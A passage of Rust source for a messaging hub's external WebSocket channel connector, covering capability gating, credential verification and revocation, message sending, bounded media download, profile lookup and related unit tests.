    fn default_caps_for(&self, available: &[String], config: &Value) -> Vec<String> {
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return Vec::new();
        };
        let declares_calendar = manifest.profiles.iter().any(|p| p.id == "calendar.v1");
        if declares_calendar && available.iter().any(|c| c == "cal.read") {
            vec!["cal.read".to_string()]
        } else {
            Vec::new()
        }
    }

    fn auth(&self) -> AuthKind {
        AuthKind::Credential
    }

    fn fields(&self) -> &[FieldDef] {
        &self.fields
    }

    fn display_fields(&self) -> Vec<FieldOut> {
        self.fields
            .iter()
            .map(|f| {
                let mut out = FieldOut::from_def(f);
                match f.key {
                    URL => {
                        out.label = steve_i18n::t!("channels.text.field_ext_url");
                        out.hint = Some(steve_i18n::t!("channels.text.field_ext_url_hint"));
                    }
                    TOKEN => {
                        out.label = steve_i18n::t!("channels.text.field_ext_token");
                    }
                    PIN => {
                        out.label = steve_i18n::t!("channels.text.field_ext_pin");
                        out.hint = Some(steve_i18n::t!("channels.text.field_ext_pin_hint"));
                    }
                    _ => {}
                }
                out
            })
            .collect()
    }

    fn integration(&self) -> Integration {
        Integration {
            provider: SYSTEM.into(),
            provider_name: steve_i18n::t!("channels.text.ext_ws_name"),
            identity: self.identity.name().into(),
            capabilities: match self.identity {
                Identity::Self_ => vec![
                    CapSpec::supported("channel", &["msg.receive"])
                        .with_note(&steve_i18n::t!("channels.text.ext_channel_note")),
                    CapSpec::supported("send_as_you", &["msg.send_as_user"])
                        .with_note(&steve_i18n::t!("channels.text.ext_send_note")),
                ],
                Identity::Bot => vec![
                    CapSpec::supported("channel", &["msg.receive", "msg.send"])
                        .with_note("以机器人的身份接收、发送和回复消息"),
                ],
            },
        }
    }

    fn integration_for(&self, config: &Value) -> Integration {
        let mut base = self.integration();
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return base;
        };
        let derived = connector_cap_specs(&manifest, self.identity);
        let messaging = ext_ws_has_messaging(config, &derived);
        let mut specs: Vec<CapSpec> = if messaging {
            base.capabilities
        } else {
            Vec::new()
        };
        for spec in derived {
            if !specs.iter().any(|existing| existing.area == spec.area) {
                specs.push(spec);
            }
        }
        if specs.is_empty() {
            return self.integration();
        }
        base.capabilities = specs;
        base
    }

    fn connection_capabilities(
        &self,
        integration: &Integration,
        enabled: &[String],
        available: &[String],
        config: &Value,
    ) -> Vec<CapState> {
        let write_gate = self.write_gate_cap();
        let write_allowed = available.iter().any(|c| c == write_gate);
        let write_enabled = write_allowed && enabled.iter().any(|c| c == write_gate);
        integration
            .capabilities
            .iter()
            .map(|spec| {
                if spec.area == "channel" || spec.area == "send_as_you" {
                    return cap_state(spec, enabled, available, config);
                }
                if spec.planned {
                    return CapState {
                        area: spec.area.clone(),
                        state: "planned",
                        missing_scopes: Vec::new(),
                        suggested_scopes: Vec::new(),
                        caps: Vec::new(),
                        note: spec.note.clone(),
                    };
                }
                let mut any_allowed = false;
                let mut live_caps = Vec::new();
                for cap in &spec.caps {
                    if steve_modules::accounts::connections::CAPS.contains(&cap.as_str()) {
                        if available.iter().any(|c| c == cap) {
                            any_allowed = true;
                            if enabled.iter().any(|c| c == cap) {
                                live_caps.push(cap.clone());
                            }
                        }
                    } else if cap.ends_with(".write") {
                        // Runtime connector dispatch gates non-read-only operations on
                        // `msg.send_as_user` (self) or `msg.send` (bot).
                        if write_allowed {
                            any_allowed = true;
                            if write_enabled {
                                live_caps.push(cap.clone());
                            }
                        }
                    } else {
                        any_allowed = true;
                        live_caps.push(cap.clone());
                    }
                }
                let state = if !live_caps.is_empty() {
                    "on"
                } else if any_allowed {
                    "off"
                } else {
                    "missing"
                };
                CapState {
                    area: spec.area.clone(),
                    state,
                    missing_scopes: Vec::new(),
                    suggested_scopes: Vec::new(),
                    caps: live_caps,
                    note: spec.note.clone(),
                }
            })
            .collect()
    }

    fn integration_detail(
        &self,
        config: &Value,
        _caps: &[steve_modules::accounts::connections::CapState],
    ) -> Option<Value> {
        Some(json!({"external_write_policy": {
            "policy": config.get(WRITE_POLICY),
            "observed_at": config.get(WRITE_POLICY_AT),
        }}))
    }

    fn reauth_question(&self, account: &str) -> String {
        format!("{account} 的渠道服务需要重新连接")
    }

    /// The URL and pin, when the request carries them in `config` (the form's plain fields are
    /// checked again by `verify`, and before every dial).
    fn check_config(&self, _cx: &StartCx<'_>, config: &Value) -> Result<(), ProviderError> {
        if let Some(url) = config.get(URL).and_then(Value::as_str) {
            endpoint::check(url, config.get(PIN).and_then(Value::as_str))
                .map_err(|e| ProviderError::Rejected(e.message()))?;
        }
        Ok(())
    }

    /// The channel service vouches for who is signed in there; the connection is yours.
    fn claims_self(&self) -> bool {
        self.identity == Identity::Self_
    }

    async fn verify(&self, cx: &ConnCx) -> Result<AccountInfo, ProviderError> {
        let (s, _notes, me) = self.open(cx).await.map_err(OpenFail::into_provider)?;
        s.close(1000, "verified");
        let known = known_systems(cx);
        let has_messaging = hello_has_messaging(s.hello());
        let mut info = AccountInfo::new(account_handle(&me), me.display.clone()).config(json!({
            "identity": me.identity.name(),
            REALM: me.realm,
            ME: me.primary.to_value(),
            "server": s.hello().server,
            "connector": s.hello().connector,
            CHANNEL_MESSAGING: has_messaging,
            PLATFORM: s.hello().platform,
            SUPPORTS_REVOKE: s.has(FEATURE_DISCONNECT),
            WRITE_POLICY: s.status().write_policy.name(),
            WRITE_POLICY_AT: cx.connections().modules().clock.now(),
        }));
        info.strict_identity_owner = true;
        if self.identity == Identity::Bot {
            info = info.owner(Owner::Bot).kind("app_bot");
        }
        if me.primary.kind == HandleKind::Email {
            info = info.alias("mail", &me.primary.value.to_lowercase());
        }
        for a in &me.aliases {
            if let Some(h) = hub_ref(a, &me.realm, &known) {
                info = info.alias(&h.system, &h.handle);
            }
        }
        Ok(info)
    }

    /// The feed's session when it runs (a session that is not usable is a failure, never a
    /// re-authorization: the channel service brings it back); else a dial.
    async fn health(&self, cx: &ConnCx) -> Health {
        if let Some(s) = self.live(cx.id()) {
            Self::remember_write_policy(cx, &s).await;
            return match s.status().status {
                SessionStatus::Ok => Health::Ok,
                SessionStatus::Expired => {
                    Health::Failed(steve_i18n::t!("channels.ext_ws.session_expired"))
                }
                SessionStatus::Locked => {
                    Health::Failed(steve_i18n::t!("channels.ext_ws.session_locked"))
                }
            };
        }
        match self.open(cx).await {
            Ok((s, _, me)) => {
                s.close(1000, "health");
                match same_identity(cx.config(), &me) {
                    Ok(()) => {
                        Self::remember_write_policy(cx, &s).await;
                        Health::Ok
                    }
                    Err(e) => Health::from(&e),
                }
            }
            Err(e) => Health::from(&e.into_provider()),
        }
    }

    fn upstream_credential_info(
        &self,
        config: &Value,
    ) -> steve_modules::accounts::connections::UpstreamCredentialInfo {
        steve_modules::accounts::connections::UpstreamCredentialInfo {
            supports_revoke: config
                .get(SUPPORTS_REVOKE)
                .and_then(Value::as_bool)
                .unwrap_or(false),
            manual_hint: config
                .get(REVOKE_HINT)
                .and_then(Value::as_str)
                .and_then(clean_manual_hint),
        }
    }

    async fn revoke(
        &self,
        cx: &ConnCx,
    ) -> Result<steve_modules::accounts::connections::UpstreamRevoke, ProviderError> {
        use steve_modules::accounts::connections::UpstreamRevoke;
        let info = self.upstream_credential_info(cx.config());
        let fallback_hint = info.manual_hint.clone();
        // Bound the entire revoke attempt (session establishment + outbound send + RPC reply)
        // under one outer timeout so a stalled peer can never block local disconnect or Vault
        // credential destruction.
        let outcome = tokio::time::timeout(REVOKE_TIMEOUT, async {
            let u = match self.session(cx).await {
                Ok(u) => u,
                Err(e) => {
                    return if info.supports_revoke {
                        UpstreamRevoke::failed(fallback_hint.clone(), e.to_string())
                    } else {
                        UpstreamRevoke::unsupported(fallback_hint.clone())
                    };
                }
            };
            if !u.s.has(FEATURE_DISCONNECT) {
                return UpstreamRevoke::unsupported(fallback_hint.clone());
            }
            match u
                .s
                .call(
                    FEATURE_DISCONNECT,
                    json!({ "revoke_upstream": true }),
                    REVOKE_TIMEOUT,
                )
                .await
            {
                Ok(v) => parse_disconnect_revoke(&v, fallback_hint.clone()),
                Err(CallError::Rpc(ref rpc)) if rpc.reason == Reason::Unsupported => {
                    UpstreamRevoke::unsupported(fallback_hint.clone())
                }
                Err(e) => UpstreamRevoke::failed(fallback_hint.clone(), call_err(e).to_string()),
            }
        })
        .await;
        match outcome {
            Ok(res) => Ok(res),
            Err(_) => Ok(if info.supports_revoke {
                UpstreamRevoke::failed(info.manual_hint, "disconnect revoke timed out")
            } else {
                UpstreamRevoke::unsupported(info.manual_hint)
            }),
        }
    }
}

fn is_forbidden_hint_char(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{061C}'
                | '\u{200E}'..='\u{200F}'
                | '\u{2028}'..='\u{202E}'
                | '\u{2066}'..='\u{2069}'
                | '\u{FEFF}'
        )
}

fn clean_manual_hint(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.len() > MAX_MANUAL_HINT_BYTES
        || trimmed.chars().any(is_forbidden_hint_char)
    {
        return None;
    }
    Some(trimmed.to_owned())
}

fn parse_disconnect_revoke(
    v: &Value,
    trusted_hint: Option<String>,
) -> steve_modules::accounts::connections::UpstreamRevoke {
    use steve_modules::accounts::connections::UpstreamRevoke;
    // Never accept a remote `manual_hint` over the wire: remote `ext_ws` peers are untrusted
    // and must not inject copyable terminal commands into the Hub UI. Only the Hub-recorded
    // manifest `revoke_hint` (`trusted_hint`) is surfaced as a copyable hint.
    let hint = trusted_hint;
    match v.get("revoked").and_then(Value::as_str) {
        Some("ok") | Some("revoked") => UpstreamRevoke::revoked(),
        Some("unsupported") => UpstreamRevoke::unsupported(hint),
        Some("failed") => UpstreamRevoke::failed(
            hint,
            v.get("error")
                .and_then(Value::as_str)
                .unwrap_or("upstream revoke failed"),
        ),
        _ => UpstreamRevoke::failed(hint, "invalid disconnect revoke response"),
    }
}

impl ExtWs {
    async fn send_message_inner(
        &self,
        cx: &ConnCx,
        to: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        let realm = cx.config_str(REALM).unwrap_or_default().to_string();
        let mentions: Vec<Value> = content
            .at
            .iter()
            .filter_map(|h| Handle::from_hub(SYSTEM, h, &realm))
            .map(|h| h.to_value())
            .collect();
        let mut params = json!({"text": content.text});
        if !mentions.is_empty() {
            params["mentions"] = mentions.into();
        }
        let key = Some(wire::idempotency_key(&key.0));
        let v = match to {
            ActTarget::Space { ext_id } => {
                params["chat_id"] = ext_id.clone().into();
                self.write(cx, "messages.send", "messages.send", params, key)
                    .await?
            }
            ActTarget::Reply { to, in_thread } => {
                params["chat_id"] = to.space_ext_id.clone().into();
                params["to"] = target(to)?;
                params["in_thread"] = (*in_thread).into();
                self.write(cx, "messages.reply", "messages.reply", params, key)
                    .await?
            }
        };
        let source_id = v
            .get("source_id")
            .and_then(Value::as_str)
            .filter(|s| wire::opaque_ok(s, 256))
            .ok_or_else(|| {
                ProviderError::Transient(steve_i18n::t!(
                    "channels.ext_ws.unavailable",
                    detail = "a send result without a source_id"
                ))
            })?;
        let mut sent = match wire::opt_id(&v, "id").ok().flatten() {
            Some(id) => Sent::id(id),
            None => Sent::without_id(),
        }
        .source_id(source_id);
        if let Some(t) = v.get("created_ms").and_then(Value::as_i64) {
            sent = sent.created(t);
        }
        if let Some(t) = wire::opt_id(&v, "thread_id").ok().flatten() {
            sent = sent.thread_key(t);
        }
        Ok(sent)
    }
}

#[async_trait]
impl ActAsUser for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    fn send_dedup(&self) -> Option<Duration> {
        // Personal sends use this trait rather than ChannelAdapter. The wire protocol's
        // mandatory 24-hour guarantee applies to the same key and payload on both paths.
        Some(Duration::from_secs(24 * 3600))
    }

    async fn send(
        &self,
        cx: &ConnCx,
        to: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        self.require_identity(Identity::Self_)?;
        self.send_message_inner(cx, to, content, key).await
    }

    fn supports_reactions(&self) -> bool {
        true
    }

    fn supports_recall(&self) -> bool {
        true
    }

    async fn add_reaction(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        kind: ReactionKind,
    ) -> Result<String, AdapterError> {
        self.require_identity(Identity::Self_)?;
        let params = json!({"chat_id": msg.space_ext_id, "target": target(msg)?,
            "emoji": ActAsUser::reaction_emoji(self, kind)});
        let key = format!(
            "r:{}:{}",
            msg.source_id.as_deref().or(msg.id()).unwrap_or_default(),
            kind.code()
        );
        let v = self
            .write(
                cx,
                "reactions.add",
                "reactions",
                params,
                Some(wire::idempotency_key(&key)),
            )
            .await?;
        Ok(v.get("reaction_id")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_string())
    }

    async fn remove_reaction(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        reaction_id: &str,
    ) -> Result<(), AdapterError> {
        self.require_identity(Identity::Self_)?;
        let params = json!({"chat_id": msg.space_ext_id, "target": target(msg)?,
            "reaction_id": reaction_id});
        self.write(cx, "reactions.remove", "reactions", params, None)
            .await?;
        Ok(())
    }

    async fn recall(&self, cx: &ConnCx, msg: &MessageRef) -> Result<(), AdapterError> {
        self.require_identity(Identity::Self_)?;
        let params = json!({"chat_id": msg.space_ext_id, "target": target(msg)?});
        self.write(cx, "messages.recall", "messages.recall", params, None)
            .await?;
        Ok(())
    }
}

#[async_trait]
impl MediaFetch for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    /// `GET <origin>/v1/media/<key>` with the bearer, same origin only, no redirects, at most
    /// `max` bytes (§8).
    async fn download(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        key: &str,
        _image: bool,
        max: usize,
    ) -> Result<Vec<u8>, MediaError> {
        if key.is_empty() {
            return Err(MediaError::NoKey);
        }
        let (ep, token) = self.endpoint(cx).await.map_err(|e| match e {
            ProviderError::Auth(_) => MediaError::NoPermission,
            _ => MediaError::Disconnected,
        })?;
        ep.guard().map_err(|_| MediaError::NoPermission)?;
        let url = ep
            .media_url(key, &msg.space_ext_id, msg.source_id.as_deref(), msg.id())
            .map_err(|_| MediaError::NoKey)?;
        let mut b = reqwest::Client::builder()
            .redirect(reqwest::redirect::Policy::none())
            .timeout(self.timing.media);
        if let Ok(Some(tls)) = steve_node_wire::tls::client_config(&ep.trust) {
            b = b.use_preconfigured_tls((*tls).clone());
        }
        let client = b.build().map_err(|_| MediaError::Provider)?;
        let res = client
            .get(url)
            .bearer_auth(token.as_str())
            .header("X-Max-Bytes", max.to_string())
            .send()
            .await
            .map_err(|e| {
                if e.is_timeout() {
                    MediaError::Timeout
                } else {
                    MediaError::Provider
                }
            })?;
        drop(token);
        let status = res.status().as_u16();
        match status {
            200 => {}
            401 => {
                cx.report(Health::Auth(steve_i18n::t!("channels.ext_ws.unauthorized")))
                    .await;
                return Err(MediaError::NoPermission);
            }
            403 => return Err(MediaError::NoPermission),
            404 => return Err(MediaError::NotFound),
            410 => {
                let body: Value = res.json().await.unwrap_or(Value::Null);
                return Err(
                    if body.get("reason").and_then(Value::as_str) == Some("recalled") {
                        MediaError::Recalled
                    } else {
                        MediaError::Gone
                    },
                );
            }
            413 => return Err(MediaError::TooLarge),
            429 => return Err(MediaError::Busy),
            300..=399 => return Err(MediaError::Provider),
            500..=599 => return Err(MediaError::Timeout),
            _ => return Err(MediaError::Provider),
        }
        if res.content_length().is_some_and(|n| n as usize > max) {
            return Err(MediaError::TooLarge);
        }
        let mut res = res;
        let mut out = Vec::new();
        loop {
            match res.chunk().await {
                Ok(Some(c)) => {
                    if out.len() + c.len() > max {
                        return Err(MediaError::TooLarge);
                    }
                    out.extend_from_slice(&c);
                }
                Ok(None) => break,
                Err(e) if e.is_timeout() => return Err(MediaError::Timeout),
                Err(_) => return Err(MediaError::Provider),
            }
        }
        Ok(out)
    }
}

#[async_trait]
impl HistoryRead for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    async fn read(
        &self,
        cx: &ConnCx,
        space_ext_id: &str,
        from_ms: i64,
        to_ms: i64,
        limit: usize,
    ) -> Result<Vec<InboundMessage>, AdapterError> {
        let u = self.session(cx).await?;
        let now = cx.connections().modules().clock.now();
        let realm = u.s.hello().realm.clone();
        // the Hub's range includes `to_ms`; the protocol's does not
        let (msgs, _) = read_range(
            &u.s,
            space_ext_id,
            from_ms,
            to_ms.saturating_add(1),
            limit,
            u.s.limits().history_max_limit,
            GAP_PAGES,
            now,
        )
        .await
        .map_err(call_err)?;
        let known = known_systems(cx);
        Ok(msgs
            .iter()
            .map(|m| inbound(m, &realm, &known, "history"))
            .collect())
    }
}

#[async_trait]
impl ProfileAdapter for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    /// `people.get` for the handles of this service (§4.5); the space's member list is not read.
    async fn resolve_profiles(
        &self,
        cx: &ConnCx,
        q: &ProfileQuery,
    ) -> Result<ProfileAnswer, AdapterError> {
        let mut answer = ProfileAnswer::default();
        let realm = cx.config_str(REALM).unwrap_or_default().to_string();
        let users: Vec<Handle> = q
            .handles
            .iter()
            .filter_map(|h| Handle::from_hub(&h.system, &h.handle, &realm))
            .collect();
        if users.is_empty() {
            return Ok(answer);
        }
        let u = self.session(cx).await?;
        if !u.s.has("people.get") {
            return Ok(answer);
        }
        let known = known_systems(cx);
        for chunk in users.chunks(u.s.limits().max_ids_per_call.max(1)) {
            let users: Vec<Value> = chunk.iter().map(Handle::to_value).collect();
            let v = ExtWs::read(
                &u.s,
                "people.get",
                json!({"users": users}),
                u.s.timing().call,
            )
            .await
            .map_err(call_err)?;
            for p in v
                .get("people")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                let Some(h) = p.get("user").and_then(|h| Handle::parse(h).ok()) else {
                    continue;
                };
                let Some(handle) = hub_ref(&h, &realm, &known) else {
                    continue;
                };
                answer.profiles.push(Profile {
                    handle: Some(handle),
                    name: wire::text_field(p, "display", 256).unwrap_or_default(),
                    avatar_url: wire::text_field(p, "avatar_url", 2048),
                    email: wire::text_field(p, "email", 256),
                    directory: p.get("directory").and_then(Value::as_bool).unwrap_or(false),
                    title: wire::text_field(p, "title", 256),
                    ..Profile::default()
                });
            }
            for m in v
                .get("missing_permissions")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                if let Some(scope) = wire::text_field(m, "scope", 256) {
                    answer.missing(
                        &scope,
                        &wire::text_field(m, "purpose", 256).unwrap_or_default(),
                    );
                }
            }
        }
        Ok(answer)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A body the remote could not render is read from a Feishu message in `raw`; a real text, or a
    /// `raw` of another shape, is left alone.
    #[test]
    fn a_placeholder_is_read_again_from_a_feishu_raw() {
        crate::adapters::feishu::register_platform();
        let post = json!({"msg_type": "post", "body": {"content": json!({"title": "周报", "content": [
            [{"tag": "text", "text": "本周完成迁移"}],
            [{"tag": "img", "image_key": "img_k"}]
        ]}).to_string()}});
        let (text, atts) = body_from_raw("[unsupported message]", &post).expect("read");
        assert_eq!(text, "周报\n本周完成迁移\n[图片]");
        assert!(
            atts.is_empty(),
            "platform media keys never come along: {atts:?}"
        );
        let card = json!({"msg_type": "interactive", "body": {"content": json!({
            "title": "示例卡片标题",
            "elements": [[{"tag": "text", "text": "请在本周内处理"}]]
        }).to_string()}});
        let (text, atts) = body_from_raw("", &card).expect("card");
        assert!(
            text.contains("示例卡片标题") && text.contains("请在本周内处理"),
            "{text}"
        );
        assert_eq!(atts.len(), 1);
        assert_eq!(atts[0]["type"], "card");
        assert!(body_from_raw("你好", &post).is_none());
        assert!(body_from_raw("[unsupported message]", &json!({})).is_none());
    }

    #[test]
    fn the_identity_must_stay_the_same() {
        let me = Me {
            identity: Identity::Self_,
            realm: "acme".into(),
            primary: Handle::id("u_123"),
            display: "Ada".into(),
            named: true,
            aliases: Vec::new(),
        };
        let cfg = json!({REALM: "acme", ME: {"kind": "id", "value": "u_123"}});
        assert!(same_identity(&cfg, &me).is_ok());
        let other = Me {
            primary: Handle::id("u_999"),
            ..me.clone()
        };
        assert!(matches!(
            same_identity(&cfg, &other),
            Err(ProviderError::Auth(_))
        ));
        let realm = Me {
            realm: "other".into(),
            ..me.clone()
        };
        assert!(same_identity(&cfg, &realm).is_err());
        assert_eq!(account_handle(&me), "acme:id:u_123");
    }
}

#[async_trait]
impl crate::connector::ConnectorTools for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    async fn catalog(&self, cx: &ConnCx) -> Result<Option<crate::connector::Manifest>, String> {
        // Discovery must remain usable without waking every remote service. The live handshake
        // wins; otherwise use connect-time metadata. Dispatch always opens/checks a real session
        // and compares its current declaration before sending, so this cache grants no permission.
        if let Some(s) = self.live(cx.id()) {
            if s.status().status != SessionStatus::Ok {
                return Err("connector session is not signed in".into());
            }
            return Ok(s.hello().connector.clone());
        }
        cx.config()
            .get("connector")
            .filter(|v| !v.is_null())
            .map(crate::connector::Manifest::parse)
            .transpose()
    }

    async fn call(
        &self,
        cx: &ConnCx,
        op: &crate::connector::Operation,
        args: Value,
        key: &str,
    ) -> Result<Value, String> {
        if !op.read_only() {
            self.hub_writable(cx).map_err(|e| e.to_string())?;
        }
        let guard = self.session(cx).await.map_err(|e| e.to_string())?;
        let s = &guard.s;
        if s.status().status != SessionStatus::Ok {
            return Err("connector session is not signed in".into());
        }
        if self.identity == Identity::Bot && op.as_you() {
            return Err("a bot connection cannot act as you".into());
        }
        let current = s
            .hello()
            .connector
            .as_ref()
            .and_then(|m| m.operations.iter().find(|o| o.name == op.name))
            .ok_or("connector operation no longer declared")?;
        if current != op {
            return Err("connector declaration changed; discover again".into());
        }
        let mut p = json!({"name": op.name, "arguments": args});
        if !op.read_only() {
            writable(s).map_err(|e| e.to_string())?;
            if key.is_empty() {
                return Err("write requires a request identity".into());
            }
            self.pace(cx.id(), s).await;
            self.hub_writable(cx).map_err(|e| e.to_string())?;
            writable(s).map_err(|e| e.to_string())?;
            p["expected_sender"] = expected_sender(cx).map_err(|e| e.to_string())?;
            p["expected_identity"] = self.identity.name().into();
            p["idempotency_key"] = wire::idempotency_key(key).into();
        }
        // Deliberately not ExtWs::read/write: neither a read nor write is replayed here.
        match s.call("connector.call", p, s.timing().call).await {
            Ok(v) => Ok(v),
            Err(CallError::Timeout | CallError::Closed(_)) if !op.read_only() => {
                Ok(json!({"status": "unknown", "request_id": key, "retry": false}))
            }
            Err(e) => {
                if e.reason() == Some(Reason::WriteForbidden) && !op.read_only() {
                    s.forbid_writes();
                    Self::remember_write_policy(cx, s).await;
                }
                Err(format!("connector call: {e:?}"))
            }
        }
    }

    async fn profile_call(
        &self,
        cx: &ConnCx,
        profile: &str,
        method: &str,
        args: Value,
    ) -> Result<Value, String> {
        let guard = self.session(cx).await.map_err(|e| e.to_string())?;
        let s = &guard.s;
        if s.status().status != SessionStatus::Ok {
            return Err("connector session is not signed in".into());
        }
        if !s
            .hello()
            .connector
            .as_ref()
            .is_some_and(|m| m.profiles.iter().any(|p| p.id == profile))
        {
            return Err(format!("connector does not declare profile {profile}"));
        }
        // a read: sent once, never replayed here (§17)
        s.call(
            "profile.call",
            json!({"profile": profile, "method": method, "arguments": args}),
            s.timing().call,
        )
        .await
        .map_err(|e| format!("profile call: {e:?}"))
    }
}

// The bot has no ActAsUser view registered. Sharing the transport does not confer self authority.
#[async_trait]
impl ChannelAdapter for ExtWs {
    fn features(&self) -> ChannelFeatures {
        super::bot_decl().features
    }
    fn preserves_source_ids(&self) -> bool {
        true
    }

    // A generic service does not promise that its platform delivers every message to a bot.
    fn receives_all(&self, _config: &Value) -> bool {
        false
    }

    async fn space_info(&self, cx: &ConnCx, ext_id: &str) -> Result<SpaceInfo, AdapterError> {
        let u = self.session(cx).await?;
        let v = Self::read(
            &u.s,
            "chats.get",
            json!({"chat_id": ext_id}),
            u.s.timing().call,
        )
        .await
        .map_err(call_err)?;
        let chat = wire::Chat::parse(&v).map_err(ProviderError::Rejected)?;
        if chat.chat_id != ext_id {
            return Err(ProviderError::Rejected("chat identity mismatch".into()).into());
        }
        Ok(SpaceInfo {
            name: chat.name.unwrap_or_else(|| ext_id.into()),
            kind: chat.kind.unwrap_or(SpaceKind::Group),
            member_count: chat.member_count.unwrap_or(0),
            bot_count: chat.bot_count,
            has_external: chat.has_external,
        })
    }

    async fn members(&self, _cx: &ConnCx, _ext_id: &str) -> Result<Vec<MemberInfo>, AdapterError> {
        Err(ProviderError::Unsupported.into())
    }

    fn send_dedup(&self) -> Option<Duration> {
        Some(Duration::from_secs(24 * 3600))
    }

    async fn send_message(
        &self,
        cx: &ConnCx,
        to: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        self.require_identity(Identity::Bot)?;
        self.send_message_inner(cx, to, content, key).await
    }

    async fn recall(&self, _cx: &ConnCx, _ext_msg_id: &str) -> Result<(), AdapterError> {
        Err(ProviderError::Unsupported.into())
    }
}

#[cfg(test)]
mod retry_sequence_tests {
    use super::*;
    #[test]
    fn rpc_wait_tables_keep_millisecond_jitter_and_server_hint() {
        for (base, expected) in [(1000, [1000, 2000, 4000]), (500, [500, 1000, 2000])] {
            let policy = rpc_backoff(Duration::from_millis(base), Duration::from_secs(60));
            for (attempt, max) in expected.into_iter().enumerate() {
                assert_eq!(
                    policy.delay(attempt as u32, &mut rand::rng()),
                    Duration::from_millis(max)
                );
                for _ in 0..64 {
                    let wait = Jitter::Full.milliseconds(
                        policy.delay(attempt as u32, &mut rand::rng()),
                        &mut rand::rng(),
                    );
                    assert!(wait <= Duration::from_millis(max));
                    assert_eq!(wait.subsec_nanos() % 1_000_000, 0);
                }
            }
        }
        let hint_policy = rpc_backoff(Duration::from_secs(1), Duration::from_secs(60));
        for ms in [0, 1, 4, 5, 1000, 60000] {
            let mut rpc = super::super::wire::RpcError::new(Reason::RateLimited, "limited");
            rpc.data["retry_after_ms"] = json!(ms);
            for _ in 0..64 {
                let Retry::After(wait) =
                    rpc_retry(&hint_policy, 2, &CallError::Rpc(rpc.clone()), Some(true))
                else {
                    panic!("hint must retry")
                };
                assert!(wait >= Duration::from_millis(ms));
                assert!(wait <= Duration::from_millis(ms + ms / 5));
                assert_eq!(wait.subsec_nanos() % 1_000_000, 0);
            }
        }
        let policy = rpc_backoff(Duration::from_secs(1), Duration::from_secs(60));
        assert!(matches!(
            rpc_retry(&policy, 0, &CallError::Timeout, None),
            Retry::Now
        ));
        assert!(matches!(
            rpc_retry(&policy, 0, &CallError::Timeout, Some(false)),
            Retry::Stop
        ));
        assert!(matches!(
            rpc_retry(&policy, 0, &CallError::Timeout, Some(true)),
            Retry::After(_)
        ));
    }
}

#[cfg(test)]
mod pacing_sequence_tests {
    use super::*;
    #[test]
    fn hello_pacing_table_preserves_rejected_tokens_and_reconfiguration() {
        let now = Instant::now();
        let mut bucket = Bucket {
            tokens: 2.0,
            at: now,
        };
        for expected in [0, 0, 500, 500] {
            assert_eq!(
                bucket.take(now, 2.0, 2.0),
                if expected == 0 {
                    None
                } else {
                    Some(Duration::from_millis(expected))
                }
            );
        }
        assert_eq!(
            bucket.take(now + Duration::from_millis(250), 2.0, 2.0),
            Some(Duration::from_millis(250))
        );
        assert_eq!(
            bucket.take(now + Duration::from_millis(500), 2.0, 2.0),
            None
        );
        // A new hello changes replenishment/burst without refilling the existing connection.
        assert_eq!(
            bucket.take(now + Duration::from_millis(500), 4.0, 8.0),
            Some(Duration::from_millis(250))
        );
        let mut rounding = Bucket {
            tokens: 1.0 - f64::EPSILON,
            at: now,
        };
        assert_eq!(
            rounding.take(now, 1.0, 1.0),
            Some(Duration::ZERO),
            "a rounded zero retry wait must not be mistaken for a consumed token"
        );
    }
}

#[cfg(test)]
mod integration_projection_tests {
    use super::*;

    #[test]
    fn calendar_connector_projects_calendar_without_im_capabilities() {
        let ext = ExtWs::new();
        let cfg = json!({
            "platform": "feishu",
            "plugin_id": "openlark-connector",
            "channel_messaging": false,
            "connector": {
                "version": 2,
                "id": "openlark-connector",
                "profiles": [
                    { "id": "calendar.v1", "caps": ["cal.read"], "features": ["changes"] }
                ]
            }
        });
        let available = ext.available_caps_for(&[], &cfg);
        assert_eq!(available, vec!["msg.receive", "cal.read"]);
        assert_eq!(ext.default_caps_for(&available, &cfg), vec!["cal.read"]);
        let integ = ext.integration_for(&cfg);
        let areas: Vec<&str> = integ.capabilities.iter().map(|c| c.area.as_str()).collect();
        assert_eq!(areas, ["calendar"]);
        let states = ext.connection_capabilities(
            &integ,
            &["msg.receive".into(), "cal.read".into()],
            &available,
            &cfg,
        );
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].area, "calendar");
        assert_eq!(states[0].state, "on");
        assert_eq!(states[0].caps, vec!["cal.read"]);
        let disabled =
            ext.connection_capabilities(&integ, &["msg.receive".into()], &available, &cfg);
        assert_eq!(disabled[0].state, "off");
        assert!(disabled[0].caps.is_empty());
    }

    #[test]
    fn connector_write_operations_respect_runtime_send_gate() {
        let write_only_cfg = json!({
            "channel_messaging": false,
            "connector": {
                "version": 2,
                "id": "docs-writer",
                "operations": [
                    {
                        "name": "edit_doc",
                        "description": "Edit doc",
                        "capability": "write",
                        "bindings": { "doc_id": "reference" },
                        "inputSchema": {
                            "type": "object",
                            "properties": { "doc_id": { "type": "string" } },
                            "required": ["doc_id"],
                            "additionalProperties": false
                        },
                        "annotations": {
                            "readOnlyHint": false,
                            "steve": { "resources": ["document"], "asYou": false }
                        }
                    }
                ]
            }
        });
        assert!(
            crate::connector::Manifest::parse(&write_only_cfg["connector"]).is_ok(),
